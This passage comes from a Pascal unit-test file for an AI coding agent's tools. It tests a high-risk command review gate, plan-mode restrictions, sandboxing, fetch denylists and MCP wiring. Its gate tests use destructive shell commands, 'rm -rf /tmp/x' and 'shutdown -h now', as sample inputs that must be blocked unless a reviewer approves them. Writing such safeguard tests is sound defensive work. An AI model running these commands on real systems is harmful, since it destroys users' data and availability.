  CheckTrue(Pos('D35', Res.Error) > 0, 'd35 cited');
end;

{ Wave 4 刀 14：D35 复核拒绝 fail-closed（通道被调但命令不执行） }
procedure TestExecHighRiskReject;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
  R: TFakeReviewer;
begin
  R := TFakeReviewer.Create;
  try
    R.Approve := False;
    Ctx := ReviewCtx(R, True);
    TryJsonParse('{"command":"rm -rf /tmp/x"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    CheckFalse(ToolExec(Ctx, Doc.Root, Res), 'blocked');
    CheckEqual(1, R.Called, 'reviewer consulted once');
    CheckTrue(Pos('rm -rf', R.LastCmd) > 0, 'reviewer saw command');
    CheckTrue(Pos('rejected', Res.Error) > 0, 'rejected cited');
  finally
    R.Free;
  end;
end;

{ Wave 4 刀 14：D35 通道故障 fail-closed }
procedure TestExecHighRiskReviewFails;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
  R: TFakeReviewer;
begin
  R := TFakeReviewer.Create;
  try
    R.Fail := True;
    Ctx := ReviewCtx(R, True);
    TryJsonParse('{"command":"shutdown -h now"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    CheckFalse(ToolExec(Ctx, Doc.Root, Res), 'blocked');
    CheckTrue(Pos('unavailable', Res.Error) > 0, 'unavailable cited');
  finally
    R.Free;
  end;
end;

{ Wave 4 刀 14：D35 批准直达执行（rm -rf 不存在路径：-f 语义零伤害 exit 0；
  reviewer 被调 + 返回 True 即证批准流经执行） }
procedure TestExecHighRiskApproveRuns;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
  R: TFakeReviewer;
begin
  R := TFakeReviewer.Create;
  try
    R.Approve := True;
    Ctx := ReviewCtx(R, True);
    TryJsonParse('{"command":"rm -rf /tmp/code888-k14-probe-never-created"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    CheckTrue(ToolExec(Ctx, Doc.Root, Res), 'approved runs (rm -f missing = exit 0)');
    CheckTrue(Res.Ok, 'result ok');
    CheckEqual(1, R.Called, 'reviewer consulted, approved, executed');
  finally
    R.Free;
  end;
end;

{ Wave 4 刀 14：D35 门禁关时高风险直行（仍受既有 permission/confirm 纵深） }
procedure TestExecHighRiskGateOff;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := ReviewCtx(nil, False);
  TryJsonParse('{"command":"echo k14-gate-off"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckTrue(ToolExec(Ctx, Doc.Root, Res), 'benign runs');
  CheckTrue(Pos('k14-gate-off', Res.Text) > 0, 'output intact');
end;

{ Wave 4 刀 14：plan 只读门矩阵（纯函数；注册表先行装配取真实 spec） }
procedure TestPlanModeGate;
var
  Spec: TToolSpec;
  Reason: string;
begin
  CheckTrue(RegisterPhase3Tools, 'register phase 3');
  CheckTrue(FindToolSpec(TOOL_READFILE, Spec), 'find ReadFile spec');
  CheckTrue(PlanModeAllowsTool(TOOL_READFILE, Spec, '{}', Reason), 'read allowed');
  CheckTrue(FindToolSpec(TOOL_GREP, Spec), 'find Grep spec');
  CheckTrue(PlanModeAllowsTool(TOOL_GREP, Spec, '{}', Reason), 'grep allowed');
  CheckTrue(FindToolSpec(TOOL_EXEC, Spec), 'find Exec spec');
  CheckFalse(PlanModeAllowsTool(TOOL_EXEC, Spec, '{"command":"ls"}', Reason), 'exec denied');
  CheckTrue(Reason <> '', 'deny reason set');
  CheckTrue(FindToolSpec(TOOL_APPLYPATCH, Spec), 'find ApplyPatch spec');
  CheckFalse(PlanModeAllowsTool(TOOL_APPLYPATCH, Spec, '{"patch":"x"}', Reason), 'patch denied');
  CheckTrue(FindToolSpec(TOOL_RUN_AGENT, Spec), 'find run_agent spec');
  CheckFalse(PlanModeAllowsTool(TOOL_RUN_AGENT, Spec, '{"prompt":"x"}', Reason), 'nested agent denied');
  CheckTrue(FindToolSpec(TOOL_PLAN, Spec), 'find plan spec');
  CheckTrue(PlanModeAllowsTool(TOOL_PLAN, Spec, '{}', Reason), 'plan allowed');
  CheckTrue(FindToolSpec(TOOL_TODO, Spec), 'find todo spec');
  CheckTrue(PlanModeAllowsTool(TOOL_TODO, Spec, '{}', Reason), 'todo allowed');
  CheckTrue(FindToolSpec(TOOL_QUESTION, Spec), 'find question spec');
  CheckTrue(PlanModeAllowsTool(TOOL_QUESTION, Spec, '{}', Reason), 'question allowed');
  CheckTrue(FindToolSpec(TOOL_PLAN_EXIT, Spec), 'find plan_exit spec');
  CheckTrue(PlanModeAllowsTool(TOOL_PLAN_EXIT, Spec, '{}', Reason), 'plan_exit allowed');
  CheckTrue(FindToolSpec(TOOL_WRITEFILE, Spec), 'find WriteFile spec');
  CheckTrue(PlanModeAllowsTool(TOOL_WRITEFILE, Spec, '{"path":"plans/draft.md"}', Reason), 'plans/ write allowed');
  CheckFalse(PlanModeAllowsTool(TOOL_WRITEFILE, Spec, '{"path":"src/x.pas"}', Reason), 'outside write denied');
  CheckFalse(PlanModeAllowsTool('', Default(TToolSpec), '{}', Reason), 'unknown denied');
  ClearTools;
end;

{ Wave 4 刀 14：plan_exit 直接调用产批准标记（确认由裁决层先行） }
procedure TestPlanExitInvoke;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckTrue(ToolPlanExit(Ctx, Doc.Root, Res), 'plan_exit ok');
  CheckTrue(Res.Ok, 'result ok');
  CheckTrue(Pos('approved', Res.Text) > 0, 'approved marker');
  CheckTrue(Pos('build', Res.Text) > 0, 'build marker');
end;

begin
  T := TTestSuite.Create('code888.tools');
  { R931：fetch 生产路默认 core NetResolveAll；测试统一注入确定性公网解析，
    避免门测依赖真实 DNS。个别腿自行切换私网/失败桩。 }
  SetFetchResolver(@K3ResolvePublic);

  { 注册表 }
  T.Test('register and find', @TestRegisterFind);
  T.Test('K81 registry object semantics', @TestK81RegistryObjectSemantics);
  T.Test('K81 singleton delegation', @TestK81SingletonDelegation);
  T.Test('register empty name fails', @TestRegisterEmptyName);
  T.Test('register nil function fails', @TestRegisterNilFunction);
  T.Test('find unknown', @TestFindUnknown);
  T.Test('overwrite same name', @TestOverwriteSameName);

  { ReadFile }
  T.Test('readfile ok', @TestReadFileOk);
  T.Test('readfile outside root', @TestReadFileOutsideRoot);
  T.Test('R719 outside-root single-source', @TestFsOutsideRootSingleSource);
  T.Test('readfile missing path', @TestReadFileMissingPath);
  T.Test('readfile large capped (B12)', @TestReadFileLargeCapped);
  T.Test('readfile cap boundary (B12)', @TestReadFileCapBoundary);
  T.Test('readfile binary refused (B12)', @TestReadFileBinaryRefused);
  T.Test('readfile empty (B12)', @TestReadFileEmpty);
  T.Test('readfile page empty (B16)', @TestReadFilePageEmpty);
  T.Test('readfile page window (B16)', @TestReadFilePageWindow);
  T.Test('readfile page tail (B16)', @TestReadFilePageTail);
  T.Test('readfile page no limit (B16)', @TestReadFilePageNoLimit);
  T.Test('readfile page out of range (B16)', @TestReadFilePageOutOfRange);
  T.Test('readfile page invalid params (B16)', @TestReadFilePageInvalid);
  T.Test('readfile legacy untouched (B16)', @TestReadFilePageLegacyUntouched);
  T.Test('readfile page binary (B16)', @TestReadFilePageBinary);
  T.Test('readfile page byte cap (B16)', @TestReadFilePageByteCap);
  T.Test('readfile page crlf (B16)', @TestReadFilePageCrlf);
  T.Test('readfile schema paging (B16)', @TestReadFileSchemaPaging);
  T.Test('readfile prefix boundary', @TestReadFilePrefixBoundary);
  T.Test('H2 symlink escape via missing parent', @TestIsPathSafeSymlinkEscapeMissingParent);
  T.Test('readfile traversal escape', @TestReadFileTraversalEscape);
  T.Test('ispathsafe degenerate roots (r2-task1)', @TestIsPathSafeDegenerateRoots);

  { ListDir }
  T.Test('listdir ok', @TestListDirOk);

  { GitStatus }
  T.Test('gitstatus no repo', @TestGitStatusNoRepo);

  { GitDiff }
  T.Test('gitdiff no repo', @TestGitDiffNoRepo);
  T.Test('T4 git status kind equivalence (old/new)', @TestT4ToolGitStatusKindEquivalence);
  T.Test('T4 git diff hunk equivalence (old/new)', @TestT4ToolGitDiffHunkEquivalence);

  { WriteFile }
  T.Test('file facts write per call', @TestWriteFileFactsPerCall);
  T.Test('file facts unknown images', @TestWriteFileFactsUnknown);
  T.Test('file facts write failure', @TestWriteFileFactsFailure);
  T.Test('file facts unreadable before', @TestWriteFileFactsUnreadable);
  T.Test('writefile ok', @TestWriteFileOk);
  T.Test('writefile empty content ok', @TestWriteFileEmptyContentOk);
  T.Test('R186 write space refusal pure', @TestWriteSpaceRefusalPure);
  T.Test('R186 write failure keeps original', @TestWriteFailureKeepsOriginal);
  T.Test('R186 write through symlink keeps link', @TestWriteThroughSymlinkKeepsLink);
  T.Test('writefile outside root', @TestWriteFileOutsideRoot);
  T.Test('writefile prefix boundary', @TestWriteFilePrefixBoundary);

  { Exec }
  T.Test('exec chain denied', @TestExecChainDenied);
  T.Test('R226 exec chain allowed when flag set', @TestExecChainAllowedWhenFlagSet);
  T.Test('exec missing command', @TestExecMissingCommand);
  T.Test('exec command not found', @TestExecNotFound);
  T.Test('exec runs and captures stdout', @TestExecRunOk);
  T.Test('exec non-zero exit surfaces code', @TestExecRunFail);
  T.Test('exec unclosed quote rejected', @TestExecUnclosedQuote);
  T.Test('exec tokenize quote edges (B121)', @TestTokenizeQuoteEdges);
  T.Test('P2-3b terminal cursor codec', @TestTerminalCursorCodec);
  T.Test('P2-3b terminal replay window', @TestTerminalReplayWindow);
  T.Test('P2-3b terminal state machine', @TestTerminalStateMachine);
  T.Test('P2-3b terminal size gate', @TestTerminalSizeValid);
  T.Test('P2-3b-wire session echo roundtrip', @TestTerminalSessionEchoRoundtrip);
  T.Test('P2-3b-wire session cat write read', @TestTerminalSessionCatWriteRead);
  T.Test('P2-3b-wire session refuses bad create', @TestTerminalSessionRefusesBadCreate);
  T.Test('P2-3b-tool refuses no sandbox', @TestTerminalToolRefusesNoSandbox);
  T.Test('P2-3b-tool create read kill', @TestTerminalToolCreateReadKill);
  T.Test('H4 terminal enforces sandbox', @TestTerminalEnforcesSandbox);
  T.Test('M13 terminal table concurrent access', @TestTerminalTableConcurrentAccess);
  T.Test('H4 sandbox blocks outside write', @TestTerminalSandboxBlocksOutsideWrite);
  T.Test('P2-3b-tool bad ops', @TestTerminalToolBadOps);

  { 输出截断 S4 }
  T.Test('truncate short text', @TestTruncateShortText);
  T.Test('truncation marker text (B104)', @TestTruncationMarkerText);
  T.Test('tool input snippet (B104)', @TestToolInputSnippet);
  T.Test('tool error text (B104)', @TestMakeToolErrText);
  T.Test('P2-117 input-shape single-source', @TestToolInputMustBeObjectSingleSource);
  T.Test('P2-120 empty-root single-source', @TestToolEmptyLogicalRootSingleSource);
  T.Test('exec invalid input clean error (B104)', @TestExecInvalidInputCleanError);
  T.Test('truncate exact max lines (B99)', @TestTruncateExactMaxLinesUntouched);
  T.Test('truncate over max lines marker (B99)', @TestTruncateOverMaxLinesMarker);
  T.Test('truncate double cap honest count (B107)', @TestTruncateDoubleCapHonestCount);
  T.Test('truncate long lines', @TestTruncateLongLines);
  T.Test('truncate large bytes', @TestTruncateLargeBytes);
  T.Test('truncate json degrades', @TestTruncateJsonDegrades);
  T.Test('truncate error not truncated', @TestTruncateErrorNotTruncated);

  { 工具进度流式 S7 }
  T.Test('progress nil callback', @TestToolProgressNil);
  T.Test('progress callback', @TestToolProgressCallback);
  T.Test('progress in invoke', @TestToolProgressInInvoke);

  { RegisterPhase3Tools }
  T.Test('register phase 3 tools', @TestRegisterPhase3Tools);
  T.Test('narrow exec/net registered + fat bridge', @TestNarrowExecNetRegistered);
  T.Test('fat bridge routes narrow', @TestFatBridgeRoutesNarrow);
  T.Test('phase3 surface has no stub wording', @TestPhase3NoStubWording);

  { 刀 22: todo / plan 工具执行 }
  T.Test('todo ok', @TestTodoToolOk);
  T.Test('todo bad status', @TestTodoToolBadStatus);
  T.Test('todo missing content', @TestTodoToolMissingContent);
  T.Test('todo empty content', @TestTodoToolEmptyContent);
  T.Test('R718 empty content single-source', @TestMetaContentEmptySingleSource);
  T.Test('todo priority', @TestTodoToolPriority);
  T.Test('todo bad priority', @TestTodoToolBadPriority);
  T.Test('todo missing items', @TestTodoToolMissingItems);
  T.Test('todo too many', @TestTodoToolTooMany);
  T.Test('plan ok', @TestPlanToolOk);
  T.Test('plan missing content', @TestPlanToolMissingContent);
  T.Test('plan empty content', @TestPlanToolEmptyContent);
  T.Test('plan too long', @TestPlanToolTooLong);

  { S8: ToolCapabilities }
  T.Test('register tool cap', @TestRegisterToolCap);
  T.Test('find tool capabilities', @TestFindToolCapabilities);

  { S9: 流式输出通道 }
  T.Test('stream nil callback', @TestStreamNil);
  T.Test('stream text chunk', @TestStreamTextChunk);
  T.Test('stream file chunk', @TestStreamFileChunk);
  T.Test('stream terminal chunk', @TestStreamTerminalChunk);
  T.Test('stream multiple chunks', @TestStreamMultipleChunks);

  { S11: 调用侧输入 schema 校验 }
  T.Test('validate input ok', @TestValidateInputOk);
  T.Test('H1 validate empty collections fast', @TestValidateEmptyCollectionsFast);
  T.Test('validate input missing required', @TestValidateInputMissingRequired);
  T.Test('validate input type mismatch', @TestValidateInputTypeMismatch);
  T.Test('validate input unknown field allowed', @TestValidateInputUnknownField);
  T.Test('validate input non-object denied', @TestValidateInputNonObject);
  T.Test('validate input empty schema skip', @TestValidateInputEmptySchema);
  T.Test('validate input null allowed', @TestValidateInputNullAllowed);
  T.Test('R924 validate input bad schema', @TestValidateInputBadSchema);
  T.Test('R924 prepare tool input', @TestR924PrepareToolInput);
  T.Test('R704 validate integer vs real', @TestValidateInputIntegerVsReal);

  { Wave 1 刀 2：检索工具 Grep/Glob }
  T.Test('grep basic literal matches', @TestGrepBasic);
  T.Test('grep keeps hits when the file scan cap is hit',
    @TestGrepKeepPartialOnFilesCap);
  T.Test('grep keeps hits when the match cap is hit',
    @TestGrepKeepPartialOnMatchesCap);
  T.Test('grep glob file filter', @TestGrepGlobFilter);
  T.Test('grep case sensitivity', @TestGrepCase);
  T.Test('grep no match succeeds empty', @TestGrepNoMatch);
  T.Test('grep empty pattern fails', @TestGrepEmptyPattern);
  T.Test('grep skips binary', @TestGrepSkipsBinary);
  T.Test('grep skips dot dirs', @TestGrepSkipsHidden);
  T.Test('grep max results truncates', @TestGrepMaxResults);
  T.Test('grep path scope', @TestGrepPathScope);
  T.Test('glob recursive pattern', @TestGlobBasic);
  T.Test('glob no match succeeds empty', @TestGlobNoMatch);
  T.Test('glob max results truncates', @TestGlobMaxResults);
  T.Test('glob files cap truncates', @TestGlobFilesCapTruncates);
  T.Test('K4.5 fuzzy subsequence recall', @TestFuzzyRecallSubsequence);
  T.Test('K4.5 fuzzy compact scores first', @TestFuzzyScoreCompactFirst);
  T.Test('K4.5 fuzzy ignores dot segments', @TestFuzzyIgnoreDotSegments);
  T.Test('K4.5 fuzzy filter order ignore cap', @TestFuzzyFilterOrderIgnoreCap);
  T.Test('K4.5 graph null explicit', @TestGraphNullExplicit);
  T.Test('K6.1 mcp server lifecycle', @TestMcpServerLifecycle);
  T.Test('K6.1 mcp prompts', @TestMcpPrompts);
  T.Test('K6.1 mcp elicit fail-closed', @TestMcpElicitFailClosed);
  T.Test('K6.1 mcp auth header', @TestMcpAuthHeader);
  T.Test('X8 mcp failure table', @TestX8McpFailureTable);
  T.Test('K3 mcp init state machine', @TestMcpInitMachine);
  T.Test('K3 mcp tool qualified name', @TestMcpToolName);
  T.Test('K3 mcp unreachable backoff', @TestMcpBackoff);
  T.Test('K3 mcp oauth flow', @TestMcpOAuth);
  T.Test('K3 mcp config diff', @TestMcpDiff);
  T.Test('K3 mcp icon quota', @TestMcpIconQuota);
  T.Test('K3 mcp disabled roundtrip', @TestMcpDisabled);
  T.Test('TC-MCP-WIRE empty store no tools', @TestMcpWireEmptyStoreNoTools);
  T.Test('R943 set tool dir rejects bad schema', @TestR943SetToolDirRejectsBadSchema);
  T.Test('TC-MCP-WIRE unready fail-closed', @TestMcpWireUnreadyFailClosed);
  T.Test('TC-MCP-WIRE disabled gate holds', @TestMcpWireDisabledGateHolds);
  T.Test('TC-MCP-WIRE gateway truncates error', @TestMcpWireGatewayTruncatesError);
  T.Test('TC-MCP-WIRE gateway calls wire', @TestMcpGatewayCallsWireViaLoopback);
  T.Test('TC-MCP-WIRE gateway disabled refuses', @TestMcpGatewayDisabledRefusesExecution);
  T.Test('TC-MCP-WIRE gateway empty args refuses', @TestMcpGatewayEmptyArgsRefuses);
  T.Test('TC-MCP-WIRE clamp timeout values', @TestMcpWireClampTimeoutValues);
  T.Test('TC-MCP-WIRE cancel preflight refuses', @TestMcpWireCancelPreflightRefuses);
  T.Test('TC-MCP-WIRE args frame guard', @TestMcpWireArgsFrameGuard);
  T.Test('TC-MCP-WIRE loopback no net', @TestMcpWireLoopbackNoNet);
  T.Test('TC-MCP assembly registers gateway', @TestMcpAssemblyRegistersGateway);
  T.Test('TC-MCP assembly disabled skips', @TestMcpAssemblyDisabledSkips);
  T.Test('TC-MCP assembly lane derive', @TestMcpAssemblyLaneDerive);
  T.Test('TC-MCP assembly generation claims once', @TestMcpAssemblyGenerationClaimsOnce);
  T.Test('TC-MCP bridge fail-closed holds', @TestMcpBridgeFailClosedHolds);
  T.Test('TC-MCP bridge handler echo', @TestMcpBridgeHandlerEcho);
  T.Test('TC-MCP bridge no provider holds', @TestMcpBridgeNoProviderQuestionHolds);
  T.Test('TC-MCP OAuth pure can step', @TestMcpOAuthPureCanStep);
  T.Test('TC-MCP OAuth known flow', @TestMcpOAuthKnownFlow);
  T.Test('TC-MCP OAuth unknown refused', @TestMcpOAuthUnknownRefused);
  T.Test('TC-MCP OAuth refresh reset', @TestMcpOAuthRefreshReset);
  T.Test('TC-MCP OAuth memory header', @TestMcpOAuthMemoryHeader);
  T.Test('TC-MCP liveness cooldown', @TestMcpLivenessCooldown);
  T.Test('TC-MCP liveness lease expiry', @TestMcpLivenessLeaseExpiry);
  T.Test('TC-MCP liveness init handshake', @TestMcpLivenessInitHandshake);
  T.Test('TC-MCP liveness tick nil skip', @TestMcpLivenessTickNilSkip);
  T.Test('TC-MCP liveness pollonce counts ready', @TestMcpPollOnceCountsReady);
  T.Test('TC-MCP liveness retry single-source', @TestMcpLivenessRetryWaitSingleSource);
  T.Test('TC-MCP shape dunder rejected', @TestMcpShapeDoubleUnderscoreRejected);
  T.Test('TC-MCP shape split malformed', @TestMcpShapeSplitMalformed);
  T.Test('TC-MCP shape diff three tables', @TestMcpShapeDiffThreeTables);
  T.Test('TC-MCP shape diff bad snapshot', @TestMcpShapeDiffBadSnapshot);
  T.Test('TC-MCP shape icon empty true', @TestMcpShapeIconEmptyTrue);
  T.Test('TC-MCP shape icon over limit', @TestMcpShapeIconOverLimit);
  T.Test('TC-MCP shape disabled roundtrip keeps', @TestMcpShapeDisabledRoundtripKeeps);
  T.Test('TC-MCP shape taxonomy prefix', @TestMcpShapeTaxonomyMcpPrefix);
  T.Test('TC-MCP dual isolation registries', @TestMcpDualIsolationRegistries);
  T.Test('TC-MCP dual stores isolated', @TestMcpDualStoresIsolated);
  T.Test('TC-MCP bridge install hit', @TestMcpBridgeInstallHit);
  T.Test('TC-MCP bridge refuse cancelled', @TestMcpBridgeRefuseCancelled);
  T.Test('TC-MCP bridge installed no-provider holds', @TestMcpBridgeInstalledNoProviderHolds);
  T.Test('TC-MCP close broadcasts', @TestMcpCloseBroadcasts);
  T.Test('TC-MCP shape raw display check', @TestMcpShapeRawDisplayCheck);
  T.Test('TC-MCP shape stash forget disabled file', @TestMcpShapeStashForgetDisabledFile);
  T.Test('TC-MCP assembly lane skips disabled', @TestMcpAssemblyLaneSkipsDisabled);
  T.Test('TC-MCP OAuth transport fake', @TestMcpOAuthTransportFake);
  T.Test('TC-MCP OAuth refresh denied holds ready', @TestMcpOAuthRefreshDeniedHoldsReady);
  T.Test('TC-MCP OAuth persist failure fails closed', @TestMcpOAuthPersistFailureFailsClosed);
  { T-24 MCP user closure: config → spawn → per-tool registry → recovery }
  T.Test('T-24 mcp config parse', @TestT24ConfigParse);
  T.Test('T-24 mcp config fail-fast', @TestT24ApplyConfigFailFast);
  T.Test('T-24 mcp start/list/call', @TestT24StartListCall);
  T.Test('T-24 mcp allowlist disabled', @TestT24AllowlistDisabled);
  T.Test('T-24 mcp start failure isolation', @TestT24StartFailureIsolation);
  T.Test('T-24 mcp crash recovery', @TestT24CrashRecovery);
  T.Test('T-24b mcp wire failure text observable', @TestMcpWireFailureTextObservable);
  T.Test('MCP inputSchema fail-closed e2e (blocker 2)', @TestMcpBadSchemaFailClosed);
  T.Test('T-24 mcp empty config zero cost', @TestT24EmptyConfigZeroCost);
  T.Test('K6.1 registry meta', @TestRegistryMeta);
  T.Test('K6.9 media schema', @TestMediaSchema);
  T.Test('K6.9 media fail-closed', @TestMediaFailClosed);
  T.Test('K6.9 media registered', @TestMediaRegistered);
  T.Test('K13 media inspect gates', @TestMediaInspectGates);
  T.Test('K6.2 memory default off', @TestMemoryDefaultOff);
  T.Test('K6.2 memory chunk', @TestMemoryChunk);
  T.Test('K6.2 memory recall loop', @TestMemoryRecallLoop);
  T.Test('K6.2 memory persist versioned', @TestMemoryPersistVersioned);
  T.Test('K6.2 memory decision on track', @TestMemoryDecisionOnTrack);

  { Wave 1 刀 3：反问工具 Question }
  T.Test('question single select roundtrip', @TestQuestionSingle);
  T.Test('question multi select', @TestQuestionMulti);
  T.Test('question headless records and refuses', @TestQuestionHeadless);
  T.Test('question invalid label refused', @TestQuestionBadLabel);
  T.Test('question empty questions fails', @TestQuestionEmpty);
  T.Test('question optionless fails', @TestQuestionNoOptions);
  T.Test('question caps enforced', @TestQuestionCaps);
  T.Test('question single rejects two', @TestQuestionSingleTwo);

  { Wave 1 刀 4：补丁工具 ApplyPatch }
  T.Test('file facts patch lifecycle', @TestPatchFactsLifecycle);
  T.Test('file facts partial failure', @TestPatchFactsPartialFailure);
  T.Test('file facts no mutation', @TestPatchFactsNoMutation);
  T.Test('file facts actual EOL', @TestPatchFactsEOL);
  T.Test('file facts raw encoding', @TestPatchFactsRawEncoding);
  T.Test('file facts total budget', @TestPatchFactsTotalBudget);
  T.Test('file facts collector limits', @TestFileFactsCollectorLimits);
  T.Test('patch parse modify', @TestPatchParseModify);
  T.Test('patch parse create delete', @TestPatchParseCreateDelete);
  T.Test('patch parse garbage fails', @TestPatchParseGarbage);
  T.Test('patch apply modify exact', @TestPatchApplyModify);
  T.Test('patch apply mismatch fails', @TestPatchApplyMismatch);
  T.Test('P2-115 patch hunk prefix single-source', @TestPatchHunkPrefixSingleSource);
  T.Test('P2-118 patch parse-text single-source', @TestPatchParseTextSingleSource);
  T.Test('P2-121 patch target-suffix single-source', @TestPatchTargetSuffixSingleSource);
  T.Test('P2-122 patch assembly-remain single-source', @TestPatchAssemblyRemainSingleSource);
  T.Test('P2-123 patch apply-suffix single-source', @TestPatchApplySuffixSingleSource);
  T.Test('patch apply offset gap copy', @TestPatchApplyOffset);
  T.Test('patch newline preserved', @TestPatchNewline);
  T.Test('patch dry run validates only', @TestPatchDryRun);
  T.Test('patch real apply roundtrip', @TestPatchRoundtrip);
  T.Test('R22 patch targets missing target', @TestPatchTargetsMissingTarget);
  T.Test('R22 patch targets actual execution', @TestPatchTargetsActualExecution);
  T.Test('R22 patch targets delete only', @TestPatchTargetsDeleteOnly);
  T.Test('R22 patch targets errors', @TestPatchTargetsErrors);
  T.Test('R22 patch targets caps', @TestPatchTargetsCaps);
  T.Test('R22 patch targets spelling', @TestPatchTargetsSpelling);
  T.Test('M-P2L1 changeset build splits', @TestChangeSetBuildSplits);
  T.Test('M-P2L1 changeset approve all', @TestChangeSetApproveAll);
  T.Test('M-P2L1 changeset approve one', @TestChangeSetApproveOne);
  T.Test('P2-2 changeset apply refuses unapproved', @TestChangeSetApplyRefusesUnapproved);
  T.Test('P2-2 changeset apply partial refuses', @TestChangeSetApplyPartialRefuses);
  T.Test('P2-2 changeset apply empty refuses', @TestChangeSetApplyEmptyRefuses);
  T.Test('P2-2 changeset apply approved roundtrip', @TestChangeSetApplyApprovedRoundtrip);
  T.Test('P2-2 changeset apply dry run', @TestChangeSetApplyDryRun);
  T.Test('patch outside root refused', @TestPatchOutsideRoot);

  { S12: per-tool Exec 超时 }
  T.Test('exec timeout kills long run', @TestExecTimeoutKills);
  T.Test('exec cancelled token fails fast (B65)', @TestExecCancelledToken);
  T.Test('exec timeout resolve (B17)', @TestExecTimeoutResolve);
  T.Test('exec default timeout bounded (B17)', @TestExecDefaultTimeoutBounded);
  T.Test('exec stream raise contained (B17)', @TestExecStreamRaiseContained);
  T.Test('exec cancel adapter infinite event wake', @TestCancelAdapterInfiniteEventWake);
  T.Test('exec cancel adapter pre-cancelled fast', @TestCancelAdapterPreCancelledFast);
  T.Test('exec cancel adapter finite passthrough', @TestCancelAdapterFinitePassthrough);
  T.Test('exec cancel adapter local and child', @TestCancelAdapterLocalAndChild);
  T.Test('exec cancel adapter nil source', @TestCancelAdapterNilSource);

  { D29: Exec OS 沙箱（bwrap 不可用环境 skip） }
  T.Test('exec sandboxed runs', @TestExecSandboxedRun);
  T.Test('exec sandboxed write outside root rejected', @TestExecSandboxedWriteOutsideRoot);
  T.Test('sandbox dual refusal wording (M14-L6 F-D)', @TestSandboxDualRefusalWording);

  { Wave 4 刀 14：plan 闭环 + D35 复核 }
  T.Test('high-risk matrix (D35)', @TestHighRiskMatrix);
  T.Test('review verdict parse (D35)', @TestReviewVerdict);
  T.Test('exec high-risk no reviewer (D35)', @TestExecHighRiskNoReviewer);
  T.Test('exec high-risk reject (D35)', @TestExecHighRiskReject);
  T.Test('exec high-risk review fails (D35)', @TestExecHighRiskReviewFails);
  T.Test('exec high-risk approve runs (D35)', @TestExecHighRiskApproveRuns);
  T.Test('exec high-risk gate off', @TestExecHighRiskGateOff);
  T.Test('plan_exit invoke', @TestPlanExitInvoke);
  T.Test('plan mode gate', @TestPlanModeGate);
  T.Test('skill parse ok', @TestSkillParseOk);
  T.Test('skill parse shapes', @TestSkillParseShapes);
  T.Test('K6.5 agent parse', @TestAgentParse);
  T.Test('K6.5 agent load cache dual-host', @TestAgentLoadCache);
  T.Test('skill discover', @TestSkillDiscover);
  T.Test('skill discover dedup', @TestSkillDiscoverDedup);
  T.Test('skill tool ok', @TestSkillToolOk);
  T.Test('skill tool errors', @TestSkillToolErrors);
  T.Test('P2-157 skill/agent texts single-source', @TestSkillAgentTextsSingleSource);
  T.Test('P2-158 skill call texts single-source', @TestSkillCallTextsSingleSource);
  T.Test('skill registered', @TestSkillRegistered);
  T.Test('explore gate', @TestExploreGate);

  { Wave 3 刀 11：LSP 感知 }
  T.Test('lsp frame encode', @TestLspFrameEncode);
  T.Test('lsp frame decode split', @TestLspFrameDecodeSplit);
  T.Test('lsp frame rejects huge', @TestLspFrameRejectsHuge);
  T.Test('lsp op names', @TestLspOpNames);
  T.Test('lsp lang map', @TestLspLangMap);
  T.Test('R752 lsp-texts single-source', @TestLspTextsSingleSource);
  T.Test('lsp symbols doc+info', @TestLspSymbolsDocInfo);
  T.Test('lsp locations mixed', @TestLspLocationsMixed);
  T.Test('lsp calls in/out', @TestLspCallsInOut);
  T.Test('lsp diagnostics pull', @TestLspDiagnosticsPull);
  T.Test('lsp diag block clean', @TestLspDiagBlockClean);
  T.Test('lsp defaults five', @TestLspDefaultsFive);
  T.Test('lsp config roundtrip', @TestLspConfigRoundtrip);
  T.Test('lsp manager symbols via fake', @TestLspManagerSymbolsFake);
  T.Test('lsp manager definition via fake', @TestLspManagerDefinitionFake);
  T.Test('lsp manager diagnostics via fake', @TestLspManagerDiagnosticsFake);
  T.Test('K3 fetch clamp bytes', @TestK3FetchClampBytes);
  T.Test('K3 fetch clamp timeout', @TestK3FetchClampTimeout);
  T.Test('K3 fetch gate bad url', @TestK3FetchGateBadUrl);
  T.Test('K3 fetch fake body truncate', @TestK3FetchFakeTruncate);
  T.Test('K3 fetch fake failure', @TestK3FetchFakeFailure);
  T.Test('K3 fetch cancelled', @TestK3FetchCancelled);
  T.Test('K3 fetch resolve precedence', @TestK3FetchResolve);
  T.Test('K3 fetch decide to invoke honest path', @TestK3FetchDecideToInvoke);
  T.Test('K3 fetch denylist refused', @TestK3FetchDenyListRefused);
  T.Test('K3 fetch read-only refused', @TestK3FetchReadOnlyRefused);
  T.Test('K3 fetch full-access bypass', @TestK3FetchFullAccessBypass);
  T.Test('K3 fetch configured caps', @TestK3FetchConfiguredCaps);
  T.Test('K4 sandbox unavailable refuses', @TestK4SandboxUnavailableRefuses);
  T.Test('K12 domains atomic', @TestK12DomainsAtomic);
  T.Test('K12 dns postcheck', @TestK12DnsPostcheck);
  T.Test('K12 cache', @TestK12Cache);
  T.Test('K12 spill', @TestK12Spill);
  T.Test('K13 gates', @TestK13Gates);
  T.Test('R709 gate thresholds single-source', @TestK13GateThresholdsSingleSource);
  T.Test('R712 terminal unknown-session single-source', @TestTerminalUnknownSessionSingleSource);
  T.Test('R716 terminal unknown-op single-source', @TestTerminalUnknownOpSingleSource);
  T.Test('R774 terminal state single-source', @TestTerminalStateSingleSource);
  T.Test('R775 terminal missing-field single-source', @TestTerminalMissingFieldSingleSource);
  T.Test('R776 terminal session-exists single-source', @TestTerminalSessionExistsSingleSource);
  T.Test('R777 terminal create-guard single-source', @TestTerminalCreateGuardSingleSource);
  T.Test('R778 terminal op-failed single-source', @TestTerminalOpFailedSingleSource);
